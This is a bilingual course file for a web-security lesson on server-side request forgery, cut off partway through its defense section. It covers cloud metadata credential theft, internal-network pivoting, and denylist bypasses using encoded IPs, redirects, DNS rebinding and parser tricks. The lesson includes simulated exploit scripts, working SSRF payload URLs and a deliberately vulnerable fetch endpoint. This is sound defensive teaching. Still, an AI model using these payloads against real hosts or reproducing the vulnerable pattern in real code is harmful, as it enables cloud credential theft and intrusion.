/**
 * web-security — Chapter 6 — Server-side request forgery and file uploads / Chương 6 — SSRF và tải file lên
 * Soạn: Gemini 4 Neon (Antigravity) theo scratchpad agy-a-web-security/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200)
 * · soát kiến thức Claude Sonnet 5.5. Ghép bằng ghep.mjs 2026-11-29T17:13. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Chapter 6 — Server-side request forgery and file uploads|||Chương 6 — SSRF và tải file lên",
  description: "Server của bạn gọi hộ kẻ xấu.",
  lessons: [
    {
      title: "6.1 — SSRF: when your server fetches for attackers|||6.1 — SSRF: khi server đi lấy dữ liệu hộ kẻ tấn công",
      slug: "sec-6-1-ssrf",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu tận gốc lỗ hổng SSRF (OWASP A01:2025, trước là A10:2021; CWE-918): cách kẻ tấn công mượn server đi đọc Cloud Metadata 169.254.169.254 (IMDSv1 vs IMDSv2) và quét mạng nội bộ, vì sao danh sách đen bị vượt qua bằng IP biến thể, HTTP 302 redirect và DNS rebinding, cách phòng thủ nhiều lớp bằng danh sách trắng + ghim IP + tường lửa egress trên Node.js và Spring Boot, kèm 4 demo chạy thật và 8 test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.1 · SSRF and file uploads</span>
<h2>When your own server becomes the attacker's proxy — SSRF, Cloud Metadata, and defense in depth</h2>
<p class="lead">Throughout Chapter 5 (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">CSRF</a>, <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">CORS</a>, and <a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Clickjacking</a>), every attack targeted the <em>user's browser</em>. Chapter 6 flips the camera onto your <em>backend server</em>. What happens when your Node.js or Spring Boot API accepts a URL from a user — to fetch a link preview, import an avatar, generate a PDF, or call a webhook — and naively runs <code>fetch(url)</code>? An attacker can hijack your server and force it to reach addresses the public Internet could never touch: your cloud provider's secret metadata endpoint (<code>169.254.169.254</code>), internal admin panels, Redis, and private microservices. That vulnerability is <strong>SSRF — Server-Side Request Forgery</strong>, tracked as <strong>CWE-918</strong>, merged in <strong>OWASP Top 10:2025</strong> into <strong>A01:2025 Broken Access Control</strong> (previously standalone <strong>A10:2021 Server-Side Request Forgery</strong>), and listed as <strong>API7:2023</strong> in the OWASP API Security Top 10. In this lesson you will watch SSRF steal simulated cloud IAM keys and internal configs, bypass naive denylists with IP encodings, HTTP 302 redirects, and DNS rebinding, build a production-grade allowlist + IP-pinning fetcher in Node.js (plus a Spring Boot guard pattern), and lock it down with eight automated regression tests.</p>

<div class="callout warn"><strong>Ethical boundary first:</strong> every SSRF exploit, redirect bounce, and metadata probe in this lesson runs strictly inside local in-memory Node.js scripts or on <code>127.0.0.1</code> on your own machine. Never probe <code>169.254.169.254</code>, internal IP ranges, or webhook endpoints on someone else's cloud account, university system, or classmate's VPS without explicit written authorization.</div>

<h3>1. What is SSRF — from zero with an everyday picture</h3>
<p>Start with an everyday mental model. Imagine a high-security office building surrounded by a steel fence and locked glass doors. Outsiders on the sidewalk cannot walk into the internal server room or open the building's master key cabinet — the perimeter security wall stops them cold. Inside the lobby, however, sits a helpful receptionist who wears a master keycard around their neck. Now suppose the building installs a mail slot in the front glass with a sign: <em>"Write any room address on a slip of paper, drop it in, and our receptionist will walk there, photocopy whatever is on the desk, and pass the copy back out to you."</em></p>
<p>A stranger on the sidewalk does not need to break the locked doors at all. They simply scribble <em>"Master Key Cabinet — Room 169-254"</em> on a slip of paper and drop it through the slot. The receptionist — standing <strong>inside</strong> the trusted perimeter — dutifully walks over, uses their own privileged access to open the cabinet, and hands the master keys straight back out to the stranger.</p>
<p>On the web, your backend server is that receptionist, your VPC firewall / VPS <code>ufw</code> rules are the steel fence, and <strong>SSRF (Server-Side Request Forgery)</strong> is the trick of making your server send HTTP (or other network) requests to an unintended destination chosen by an attacker. Because the request originates from <em>inside</em> your server's network position, perimeter firewalls, AWS Security Groups, Docker private networks, and localhost bindings (<code>127.0.0.1</code>) all trust it.</p>

<p><strong>Where do developers accidentally build SSRF in real campus projects (SWP391), OJT internships, and production apps?</strong> Almost always in totally legitimate, everyday features:</p>
<ul>
  <li><strong>Link Preview cards:</strong> like Discord, Slack, Facebook, or LabFlow's "attach lab guide link" — the user pastes a URL, and your backend fetches the page to read its <code>&lt;title&gt;</code> and OpenGraph thumbnail.</li>
  <li><strong>Import from URL:</strong> "Upload avatar from URL", "Import CSV/JSON from link", or "Download course banner from external host" (we will combine this with file upload hardening in <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>).</li>
  <li><strong>User-configured Webhooks:</strong> a team registers a callback URL (<code>https://team-bot.example/webhook</code>) so your server sends a <code>POST</code> whenever a lab room is booked or a payment succeeds.</li>
  <li><strong>HTML-to-PDF / Screenshot workers:</strong> Puppeteer, Playwright, or <code>wkhtmltopdf</code> rendering an invoice or report that includes user-controlled HTML such as <code>&lt;img src="http://169.254.169.254/..."&gt;</code> or <code>&lt;iframe&gt;</code>.</li>
  <li><strong>Backend API proxies and image resizers:</strong> endpoints like <code>GET /api/image-proxy?url=...</code> built to work around browser CORS or resize external photos on the fly.</li>
</ul>

<p><strong>What if a student says: "My Redis, PostgreSQL, and internal admin dashboard only listen on <code>127.0.0.1</code> or my private Docker subnet — they have no public IP, so nobody from the Internet can touch them"?</strong> That assumption holds <em>only</em> while nothing inside your server forwards untrusted URLs. The moment your Express or Spring Boot container exposes an unguarded <code>fetch(req.body.url)</code> endpoint, every service reachable from that container — loopback ports, Docker sibling containers, private VPC subnets, and cloud instance metadata — is effectively exposed through your own app!</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Direct path is blocked</span><span class="lz-d">The attacker on the public Internet cannot reach <code>169.254.169.254</code> or <code>10.0.1.25:8080</code> directly — the cloud firewall drops the packet.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Attacker sends crafted URL</span><span class="lz-d">The attacker calls LabFlow's public endpoint <code>POST /api/fetch-preview</code> with <code>{"url":"http://169.254.169.254/..."}</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Server fetches from inside</span><span class="lz-d">LabFlow's backend sits <em>inside</em> the trusted perimeter and calls <code>fetch(url)</code>. The internal target sees a trusted server IP and replies <code>200 OK</code> with secrets.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Secrets leak (or state changes)</span><span class="lz-d">In basic SSRF, the server returns the fetched body in the preview response. Even if the server hides the body (Blind SSRF), internal state changes or port timing still leak.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-1-ssrf-a1.webp" alt="How SSRF bypasses network firewalls: the attacker outside the perimeter cannot reach the cloud metadata vault or internal database directly, so they send a crafted URL to the web server inside the firewall, which fetches the internal secrets and returns them to the attacker."></p>
<p><em>Above:</em> the core mental model of SSRF. Notice the red direct path bouncing off the perimeter wall, while the crafted request slips through the public web doorway so the trusted server inside does the dirty work for the attacker.</p>

<p><strong>Do not confuse SSRF with CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>) or CORS (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a>).</strong> Their acronyms look almost identical, so interviewers love asking you to contrast them:</p>
<table>
  <thead>
    <tr>
      <th>Dimension</th>
      <th>CSRF (Lesson 5.1)</th>
      <th>CORS Misconfiguration (Lesson 5.2)</th>
      <th>SSRF (This lesson)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Who sends the forged request?</td>
      <td>The <strong>victim's browser</strong></td>
      <td>The <strong>victim's browser</strong> (JS on attacker page)</td>
      <td>Your <strong>backend server</strong></td>
    </tr>
    <tr>
      <td>Whose trust is abused?</td>
      <td>User's session cookie in the browser</td>
      <td>Browser's Same-Origin Policy relaxation</td>
      <td>Server's <strong>network position</strong> inside VPC / localhost / cloud</td>
    </tr>
    <tr>
      <td>Main targets</td>
      <td>Authenticated web actions (transfer money, delete booking)</td>
      <td>Reading private API JSON responses</td>
      <td>Cloud Metadata (<code>169.254.169.254</code>), internal admin APIs, Redis, Docker/VPC services</td>
    </tr>
    <tr>
      <td>Stopped by CSRF tokens / <code>SameSite</code>?</td>
      <td>Yes</td>
      <td>Partially (for cross-site cookies)</td>
      <td><strong>No</strong> — the browser is not the one attacking; your server is!</td>
    </tr>
    <tr>
      <td>Primary defense</td>
      <td><code>SameSite=Lax</code> + <code>Sec-Fetch-Site</code> + CSRF token</td>
      <td>Exact <code>Origin</code> allowlist + <code>Vary: Origin</code></td>
      <td>Destination allowlist + DNS validation with IP pinning + disable redirects + IMDSv2 + egress firewall</td>
    </tr>
  </tbody>
</table>

<h3>2. Cloud Metadata 169.254.169.254 and internal network pivoting — see it with your own eyes</h3>
<p>Why do security engineers immediately shout <code>169.254.169.254</code> the moment they hear "SSRF"? Because on major cloud platforms (AWS, Google Cloud, Azure, DigitalOcean, Alibaba Cloud, Oracle Cloud), <code>169.254.169.254</code> is the <strong>Instance Metadata Service (IMDS)</strong>.</p>
<p>Let us unpack that from zero. The range <code>169.254.0.0/16</code> is a special <strong>link-local</strong> IPv4 block (RFC 3927) that routers <em>never</em> forward over the public Internet. When your backend runs on a cloud virtual machine (like an AWS EC2 instance), the cloud hypervisor intercepts HTTP requests from inside that VM to <code>http://169.254.169.254</code> and answers with configuration data about the VM: its region, network interfaces, startup scripts (<code>user-data</code>, which developers sometimes carelessly put database passwords into!), and — most dangerously — <strong>temporary IAM Role credentials</strong> (<code>AccessKeyId</code>, <code>SecretAccessKey</code>, <code>Token</code>).</p>
<p>Normally, cloud SDKs read those temporary credentials automatically so you do not have to hardcode AWS keys into <code>.env</code> (a good practice you will explore further in Chapter 7 and <a href="/courses/cloud-aws">Cloud Fundamentals (AWS)</a>). The dark side is that <strong>any SSRF vulnerability on that VM</strong> can ask <code>169.254.169.254</code> for those exact same IAM keys — turning a harmless "link preview" bug into full compromise of S3 buckets, databases, or your entire cloud account!</p>

<p>Compare how major cloud providers protect (or used to leave open) their metadata services, plus what exists on a self-hosted VPS:</p>
<table>
  <thead>
    <tr>
      <th>Environment</th>
      <th>Metadata / Internal Target</th>
      <th>Header / Protocol Requirement</th>
      <th>Why simple GET SSRF succeeds or fails</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>AWS EC2 (IMDSv1)</strong></td>
      <td><code>http://169.254.169.254/latest/meta-data/iam/security-credentials/&lt;role&gt;</code></td>
      <td>None — plain HTTP <code>GET</code></td>
      <td><strong>Vulnerable</strong> to single-request GET SSRF (the exact mechanism behind the 2019 Capital One breach).</td>
    </tr>
    <tr>
      <td><strong>AWS EC2 (IMDSv2)</strong></td>
      <td>Step 1: <code>PUT /latest/api/token</code> with <code>X-aws-ec2-metadata-token-ttl-seconds</code><br>Step 2: <code>GET /latest/meta-data/...</code> with <code>X-aws-ec2-metadata-token</code></td>
      <td>Two-step session handshake + custom headers + configurable IP hop limit</td>
      <td><strong>Blocks simple GET SSRF</strong> because an attacker who only controls a URL in <code>fetch(url)</code> cannot send a <code>PUT</code> with a custom header and replay the returned token.</td>
    </tr>
    <tr>
      <td><strong>Google Cloud (GCP)</strong></td>
      <td><code>http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token</code> (resolves to <code>169.254.169.254</code>)</td>
      <td>Requires <code>Metadata-Flavor: Google</code></td>
      <td>Blocks plain URL-only SSRF unless the attacker can also inject arbitrary HTTP request headers.</td>
    </tr>
    <tr>
      <td><strong>Microsoft Azure</strong></td>
      <td><code>http://169.254.169.254/metadata/identity/oauth2/token?api-version=...</code></td>
      <td>Requires <code>Metadata: true</code></td>
      <td>Blocks plain URL-only SSRF unless header injection is also possible.</td>
    </tr>
    <tr>
      <td><strong>Student VPS / Docker Compose</strong></td>
      <td><code>http://127.0.0.1:&lt;port&gt;</code>, internal services (<code>10.x</code>, <code>172.16–31.x</code>, <code>192.168.x</code>), sibling container hostnames (<code>redis:6379</code>, <code>minio:9000</code>)</td>
      <td>Often <strong>zero authentication</strong> on internal health/admin/metrics endpoints</td>
      <td><strong>Vulnerable</strong> even with zero AWS usage! Internal services often trust anything arriving from the private network.</td>
    </tr>
  </tbody>
</table>

<p>Now let us see SSRF happen live with <strong>Demo 1</strong> (<code>chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs</code>). It runs 100% locally in memory (zero npm packages, zero external traffic) and simulates a VPC containing: (1) a Cloud Metadata service at <code>169.254.169.254</code> offering both IMDSv1 and IMDSv2, (2) an internal admin service at <code>10.0.1.25:8080</code> unreachable from the public Internet, (3) a legitimate partner site, and (4) a deliberately vulnerable LabFlow <code>/api/fetch-preview</code> endpoint:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs</span>
<span class="tok-comment">// Run: node chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs</span>
<span class="tok-comment">// In-memory VPC simulation (100% local, sends no real network packets)</span>

const VALID_IMDSV2_TOKEN = 'imds-v2-session-token-demo-991a';
const MOCK_DNS = new Map([
  ['docs.labflow-partner.example', '93.184.216.34'],
  ['admin.internal.labflow', '10.0.1.25'],
]);

function simulatedVpcNetworkFetch(rawUrl, { method = 'GET', headers = {}, fromInternet = false } = {}) {
  const parsed = new URL(rawUrl);
  const host = parsed.hostname.replace(/^&#92;[|&#92;]$/g, '').toLowerCase();
  const ip = MOCK_DNS.get(host) || host;
  const port = parsed.port ? Number(parsed.port) : parsed.protocol === 'https:' ? 443 : 80;

  <span class="tok-comment">// Perimeter firewall: outsiders on the Internet CANNOT reach 169.254.169.254 or 10.x</span>
  if (fromInternet &amp;&amp; (ip === '169.254.169.254' || ip.startsWith('10.'))) {
    return { status: 0, error: 'FIREWALL_DROPPED (unreachable from public internet)' };
  }

  <span class="tok-comment">// 1. Cloud Metadata Service at 169.254.169.254:80</span>
  if (ip === '169.254.169.254' &amp;&amp; port === 80) {
    <span class="tok-comment">// IMDSv1: plain GET returns temporary IAM role credentials</span>
    if (method === 'GET' &amp;&amp; parsed.pathname === '/latest/meta-data/iam/security-credentials/labflow-ec2-role') {
      return {
        status: 200,
        body: JSON.stringify({
          Code: 'Success', Type: 'AWS-HMAC',
          AccessKeyId: 'ASIA_DEMO_FAKE_KEY_0001',
          SecretAccessKey: 'demo-fake-secret-key-do-not-use-998877',
          Token: 'IQoJb3JpZ2luX2RlbW9fb25seV90b2tlbg==',
          Expiration: '2026-11-30T04:00:00Z',
        }),
      };
    }
    <span class="tok-comment">// IMDSv2 (simplified simulation: real AWS uses the SAME /latest/meta-data/... path,</span>
    <span class="tok-comment">// differing only by requiring a token first fetched via PUT /latest/api/token)</span>
    if (method === 'GET' &amp;&amp; parsed.pathname === '/v2/latest/meta-data/iam/security-credentials/labflow-ec2-role') {
      if (headers['x-aws-ec2-metadata-token'] !== VALID_IMDSV2_TOKEN) {
        return { status: 401, body: '401 - Unauthorized (IMDSv2 requires valid PUT session token)' };
      }
      return { status: 200, body: JSON.stringify({ AccessKeyId: 'ASIA_DEMO_IMDSV2_ONLY' }) };
    }
  }

  <span class="tok-comment">// 2. Internal admin service at 10.0.1.25:8080 (no auth because devs trusted private VPC)</span>
  if (ip === '10.0.1.25' &amp;&amp; port === 8080 &amp;&amp; parsed.pathname === '/internal/config') {
    return {
      status: 200,
      body: JSON.stringify({
        service: 'labflow-internal-admin',
        redisUrl: 'redis://:demo-redis-pass-123@10.0.1.15:6379',
        dbReplica: 'postgres://readonly:demo-pass@10.0.1.20:5432/labflow',
      }),
    };
  }
  <span class="tok-comment">// ... (full script in chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs)</span>
}

<span class="tok-comment">// VULNERABLE LabFlow endpoint: trusts client-supplied URL blindly</span>
function vulnerableLabFlowPreviewEndpoint({ url }) {
  const upstream = simulatedVpcNetworkFetch(url, { method: 'GET', fromInternet: false });
  return {
    httpStatus: 200, fetchedUrl: url, upstreamStatus: upstream.status,
    previewSnippet: String(upstream.body || upstream.error).slice(0, 180),
  };
}</code></pre>
<p>Real output from running <code>node chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs</code>:</p>
<div class="out">=== Step 0 — Attacker tries reaching 169.254.169.254 directly from Internet ===
Direct result  : FIREWALL_DROPPED (unreachable from public internet)

=== Case 1 — Legitimate partner page (normal Link Preview feature) ===
Target URL     : https://docs.labflow-partner.example/rules
Upstream HTTP  : 200
Leaked preview : &lt;html&gt;&lt;head&gt;&lt;title&gt;Lab B301 Safety Rules&lt;/title&gt;&lt;/head&gt;&lt;body&gt;Welcome!&lt;/body&gt;&lt;/html&gt;

=== Case 2 — SSRF to Cloud Metadata IMDSv1 (169.254.169.254) ===
Target URL     : http://169.254.169.254/latest/meta-data/iam/security-credentials/labflow-ec2-role
Upstream HTTP  : 200
Leaked preview : {"Code":"Success","Type":"AWS-HMAC","AccessKeyId":"ASIA_DEMO_FAKE_KEY_0001","SecretAccessKey":"demo-fake-secret-key-do-not-use-998877","Token":"IQoJb3JpZ2luX2RlbW9fb25seV90b2tlbg==

=== Case 3 — Same GET SSRF against IMDSv2-enforced endpoint ===
Target URL     : http://169.254.169.254/v2/latest/meta-data/iam/security-credentials/labflow-ec2-role
Upstream HTTP  : 401
Leaked preview : 401 - Unauthorized (IMDSv2 requires valid PUT session token)

=== Case 4 — SSRF pivoting into internal admin service (10.0.1.25:8080) ===
Target URL     : http://10.0.1.25:8080/internal/config
Upstream HTTP  : 200
Leaked preview : {"service":"labflow-internal-admin","redisUrl":"redis://:demo-redis-pass-123@10.0.1.15:6379","dbReplica":"postgres://readonly:demo-pass@10.0.1.20:5432/labflow"}</div>

<p>Read those five blocks side by side. In <strong>Step 0</strong>, the perimeter firewall did its job perfectly. Yet in <strong>Case 2</strong>, one JSON request to <code>/api/fetch-preview</code> walked right through LabFlow and handed back temporary IAM credentials. In <strong>Case 3</strong>, enabling <strong>IMDSv2</strong> blocked the exact same GET SSRF with <code>401 Unauthorized</code> — proving why cloud hardening is a vital safety net. <em>(Simplified simulation note: on real AWS EC2, IMDSv1 and IMDSv2 use the exact same <code>/latest/meta-data/...</code> path — this demo only separates <code>/v2/latest/...</code> to compare both modes in one script; the real difference is that IMDSv2 requires first calling <code>PUT /latest/api/token</code> to obtain a session token and attaching it in the <code>X-aws-ec2-metadata-token</code> header.)</em> And in <strong>Case 4</strong>, even with IMDSv2 enabled, the attacker pivoted into <code>10.0.1.25:8080/internal/config</code> and extracted internal Redis and PostgreSQL credentials — proving that <em>IMDSv2 alone does not cure SSRF</em>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — "I host on a student VPS with Docker Compose, not AWS EC2, so SSRF cannot hurt me."</strong> False! On a typical VPS running Nginx + Next.js + Express + PostgreSQL + Redis in Docker, an attacker with SSRF can still: (1) hit localhost-bound admin/metrics/Prometheus/Actuator ports (<code>127.0.0.1:9090</code>, <code>127.0.0.1:8080</code>), (2) reach sibling containers on the private Docker bridge network by service name (<code>http://minio:9000</code>, <code>http://backend:4000/internal/...</code>), (3) map every open internal port by measuring response time or error messages (connection refused vs timeout), and (4) abuse your server's IP to attack third parties or bypass IP-based rate limits. Always treat SSRF as critical regardless of whether you use AWS.</p></div>

<h3>3. Why denylists fail: IP encodings, HTTP 302 redirects, and DNS rebinding</h3>
<p>After seeing Demo 1, almost every junior developer writes the same quick patch:</p>
<pre><code class="language-javascript"><span class="tok-comment">// BROKEN PATCH (illustrative — do NOT ship this!)</span>
function naiveDenylistBlocks(rawUrl) {
  const lower = rawUrl.toLowerCase();
  const forbidden = ['127.0.0.1', 'localhost', '169.254.169.254', '10.0.', 'file://'];
  return forbidden.some((bad) =&gt; lower.includes(bad));
}</code></pre>
<p>It feels clean, passes a quick manual test against <code>http://127.0.0.1</code> and <code>http://169.254.169.254</code>, and gets merged into production. Unfortunately, an attacker bypasses a string denylist — and even careless allowlists — in seconds using <strong>four classic bypass families</strong>:</p>

<ol>
  <li><strong>Alternative IP encodings (IPv4 &amp; IPv6):</strong> An IPv4 address is just a 32-bit unsigned integer! Under the WHATWG URL standard (which Node.js <code>new URL()</code>, browsers, and OS network stacks implement), the exact same IP <code>127.0.0.1</code> can be written as:
    <ul>
      <li>Decimal integer: <code>127 × 256³ + 0 × 256² + 0 × 256 + 1 = 2130706433</code> → <code>http://2130706433/</code></li>
      <li>Shorthand IPv4: <code>http://127.1/</code> (missing middle octets become zeros)</li>
      <li>Hexadecimal: <code>http://0x7f.0x0.0x0.0x1/</code> or <code>http://0x7f000001/</code></li>
      <li>Octal: <code>http://0177.0.0.1/</code> (leading zero means base 8: <code>0177₈ = 127₁₀</code>)</li>
      <li>Cloud metadata in decimal: <code>169 × 256³ + 254 × 256² + 169 × 256 + 254 = 2852039166</code> → <code>http://2852039166/latest/meta-data/</code></li>
      <li>IPv4-mapped IPv6 in hex: <code>http://[::ffff:a9fe:a9fe]/</code> (because <code>169 = 0xa9</code> and <code>254 = 0xfe</code>!)</li>
      <li>Loopback alternatives: <code>http://[::1]/</code> or <code>http://0.0.0.0/</code> (which routes to localhost on Linux and macOS).</li>
    </ul>
  </li>
  <li><strong>HTTP 3xx Redirects (including Open Redirects on an allowlisted host):</strong> Even if you parse the URL properly and verify that <code>https://promo.attacker.example/go</code> resolves to a safe public IP, standard HTTP clients — including Node's built-in <code>fetch()</code> (default <code>redirect: 'follow'</code>) and Axios — automatically follow <code>301</code>, <code>302</code>, <code>307</code>, and <code>308</code> responses! The attacker's server simply replies <code>302 Found</code> with <code>Location: http://169.254.169.254/latest/meta-data/...</code>, and your server cheerfully walks straight into the cloud metadata endpoint on hop #2 without re-running your validator. <strong>Worse still, this defeats even a strict hostname allowlist</strong> if any allowlisted partner domain has an <em>open redirect</em> endpoint (for example <code>https://docs.partner.example/redirect?next=http://169.254.169.254/...</code>): the initial host passes your allowlist, then bounces your server straight to internal metadata unless you block or re-validate every redirect hop!</li>
  <li><strong>DNS Rebinding (TOCTOU — Time-of-Check to Time-of-Use):</strong> Suppose you fix both IP encodings and redirects: you run <code>await dns.lookup(hostname)</code>, confirm the IP is public (<code>93.184.216.34</code>), and then call <code>await fetch(url)</code>. The attacker owns <code>rebind.attacker.example</code> with a DNS TTL (Time-To-Live) of <code>0</code> seconds. On lookup #1 (when your validator checks), the attacker's authoritative DNS server answers <code>93.184.216.34</code> (PASS!). Two milliseconds later, when <code>fetch()</code> performs lookup #2 to open the TCP socket, the same DNS server answers <code>169.254.169.254</code>! Your check and your connection looked at two completely different IPs.</li>
  <li><strong>URL Parser Differentials (validator reads one host, HTTP client calls another):</strong> Different libraries implement subtly different URL specs (WHATWG URL vs. RFC 3986 vs. ad-hoc regexes). When your validator checks the raw URL with one parser (say a regex or legacy <code>url.parse</code>) and then passes the original string to a different HTTP client (like <code>curl</code>, Axios, or Java <code>URL</code>), crafted inputs containing <code>@</code> userinfo, multiple <code>@</code> symbols, or backslashes (such as <code>http://safe.example@169.254.169.254/</code> or <code>http://169.254.169.254&#92;@safe.example/</code>) can make the validator see <code>safe.example</code> while the HTTP client connects to <code>169.254.169.254</code>! Always parse once with a single strict parser (<code>new URL()</code>), forbid embedded credentials and backslashes, and pass the parsed components plus pinned IP directly to the transport.</li>
</ol>

<p>Watch the first three bypasses shatter the naive denylist in <strong>Demo 2</strong> (<code>chay/sec-6-1-ssrf/02-vuot-danh-sach-den-va-redirect.mjs</code>). Notice that Node's own built-in <code>new URL(item.url).hostname</code> genuinely parses every obfuscated IP live on your machine:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-6-1-ssrf/02-vuot-danh-sach-den-va-redirect.mjs</span>
<span class="tok-comment">// Run: node chay/sec-6-1-ssrf/02-vuot-danh-sach-den-va-redirect.mjs</span>

function naiveDenylistBlocks(rawUrl) {
  const lower = rawUrl.toLowerCase();
  const forbidden = ['127.0.0.1', 'localhost', '169.254.169.254', '10.0.', 'file://'];
  return forbidden.some((bad) =&gt; lower.includes(bad));
}

const obfuscatedUrls = [
  { name: 'Plain loopback (blocked)', url: 'http://127.0.0.1:8080/internal/secret' },
  { name: 'Decimal integer IP (2130706433)', url: 'http://2130706433:8080/internal/secret' },
  { name: 'Shorthand IPv4 (127.1)', url: 'http://127.1:8080/internal/secret' },
  { name: 'Hex IPv4 (0x7f.0x0.0x0.0x1)', url: 'http://0x7f.0x0.0x0.0x1:8080/internal/secret' },
  { name: 'Octal IPv4 (0177.0.0.1)', url: 'http://0177.0.0.1:8080/internal/secret' },
  { name: 'Decimal Cloud IMDS (2852039166)', url: 'http://2852039166/latest/meta-data/' },
  { name: 'IPv4-mapped IPv6 hex ([::ffff:a9fe:a9fe])', url: 'http://[::ffff:a9fe:a9fe]/latest/meta-data/' },
];
<span class="tok-comment">// Part A tests all 7 URLs; Part B follows an HTTP 302 from promo.attacker.example;</span>
<span class="tok-comment">// Part C models a TTL=0 DNS server flipping from 93.184.216.34 to 169.254.169.254.</span></code></pre>
<p>Real output from running <code>node chay/sec-6-1-ssrf/02-vuot-danh-sach-den-va-redirect.mjs</code>:</p>
<div class="out">--- PART A: IP Encoding Bypasses against Naive String Denylist ---
[Plain loopback (blocked)]
  Raw URL        : http://127.0.0.1:8080/internal/secret
  Naive denylist : BLOCKED
  URL.hostname   : 127.0.0.1
  Fetch result   : SKIPPED (blocked by string match)
[Decimal integer IP (2130706433)]
  Raw URL        : http://2130706433:8080/internal/secret
  Naive denylist : BYPASSED!
  URL.hostname   : 127.0.0.1
  Fetch result   : HTTP 200 -&gt; {"secret":"INTERNAL_ADMIN_TOKEN_DEMO_7744"}
[Shorthand IPv4 (127.1)]
  Raw URL        : http://127.1:8080/internal/secret
  Naive denylist : BYPASSED!
  URL.hostname   : 127.0.0.1
  Fetch result   : HTTP 200 -&gt; {"secret":"INTERNAL_ADMIN_TOKEN_DEMO_7744"}
[Hex IPv4 (0x7f.0x0.0x0.0x1)]
  Raw URL        : http://0x7f.0x0.0x0.0x1:8080/internal/secret
  Naive denylist : BYPASSED!
  URL.hostname   : 127.0.0.1
  Fetch result   : HTTP 200 -&gt; {"secret":"INTERNAL_ADMIN_TOKEN_DEMO_7744"}
[Octal IPv4 (0177.0.0.1)]
  Raw URL        : http://0177.0.0.1:8080/internal/secret
  Naive denylist : BYPASSED!
  URL.hostname   : 127.0.0.1
  Fetch result   : HTTP 200 -&gt; {"secret":"INTERNAL_ADMIN_TOKEN_DEMO_7744"}
[Decimal Cloud IMDS (2852039166)]
  Raw URL        : http://2852039166/latest/meta-data/
  Naive denylist : BYPASSED!
  URL.hostname   : 169.254.169.254
  Fetch result   : HTTP 200 -&gt; {"AccessKeyId":"ASIA_DEMO_FAKE_KEY_0001","SecretAccessKey":"demo-fake-secret"}
[IPv4-mapped IPv6 hex ([::ffff:a9fe:a9fe])]
  Raw URL        : http://[::ffff:a9fe:a9fe]/latest/meta-data/
  Naive denylist : BYPASSED!
  URL.hostname   : [::ffff:a9fe:a9fe]
  Fetch result   : HTTP 200 -&gt; {"AccessKeyId":"ASIA_DEMO_FAKE_KEY_0001","SecretAccessKey":"demo-fake-secret"}

--- PART B: HTTP 302 Redirect Bypass (fetch follows redirects by default) ---
Initial URL    : https://promo.attacker.example/go
Naive denylist : BYPASSED (initial host looks public)
Final URL      : http://169.254.169.254/latest/meta-data/iam/security-credentials/labflow-ec2-role
Final HTTP     : 200
Leaked secret  : {"AccessKeyId":"ASIA_DEMO_FAKE_KEY_0001","SecretAccessKey":"demo-fake-secret"}

--- PART C: DNS Rebinding (TOCTOU — Time of Check vs Time of Use) ---
Step 1 (Check) : DNS(rebind.attacker.example) -&gt; 93.184.216.34 -&gt; validator says: ALLOW
Step 2 (Use)   : fetch() resolves DNS again -&gt; 169.254.169.254 -&gt; connects straight to Cloud IMDS!</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — validating <code>dns.lookup(hostname)</code> once, then calling plain <code>fetch(url)</code>.</strong> Even senior developers fall for this! Calling <code>dns.lookup</code> to check whether an IP is private and then passing the original <code>url</code> string to <code>fetch(url)</code> performs <em>two separate DNS lookups</em> — leaving a TOCTOU race window for DNS rebinding. Worse still, calling <code>dns.lookup(hostname)</code> without <code>{ all: true }</code> checks only one record, so a domain configured with one public IP and one private IP can slip through on the second lookup. Always inspect <strong>every</strong> returned record and <strong>pin</strong> the verified IP directly onto the outbound socket (or route traffic through an egress proxy that enforces IP blocking at connect time).</p></div>

<h3>4. Production-grade SSRF defense: Allowlist, IP pinning, and 5 layers of protection</h3>
<p>Real-world SSRF defense is never a single regex. Following the OWASP SSRF Prevention Cheat Sheet, you combine <strong>five complementary layers</strong> depending on whether your feature talks to known partners or arbitrary public URLs:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Design out URLs</span><span class="lz-v">First ask: <em>does the client really need to send a full URL?</em> If your app only fetches from a fixed partner or preset templates, accept an ID or enum (<code>templateId = "rules-b301"</code>) and map it server-side — SSRF vanishes completely.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · Strict Allowlist</span><span class="lz-v">Parse with standard <code>new URL()</code>. Allow only <code>https:</code>, port <code>443</code>, reject embedded credentials (<code>user:pass@</code>), and — whenever destinations are known — match <code>hostname</code> against an exact <code>Set</code> allowlist.</span></div>
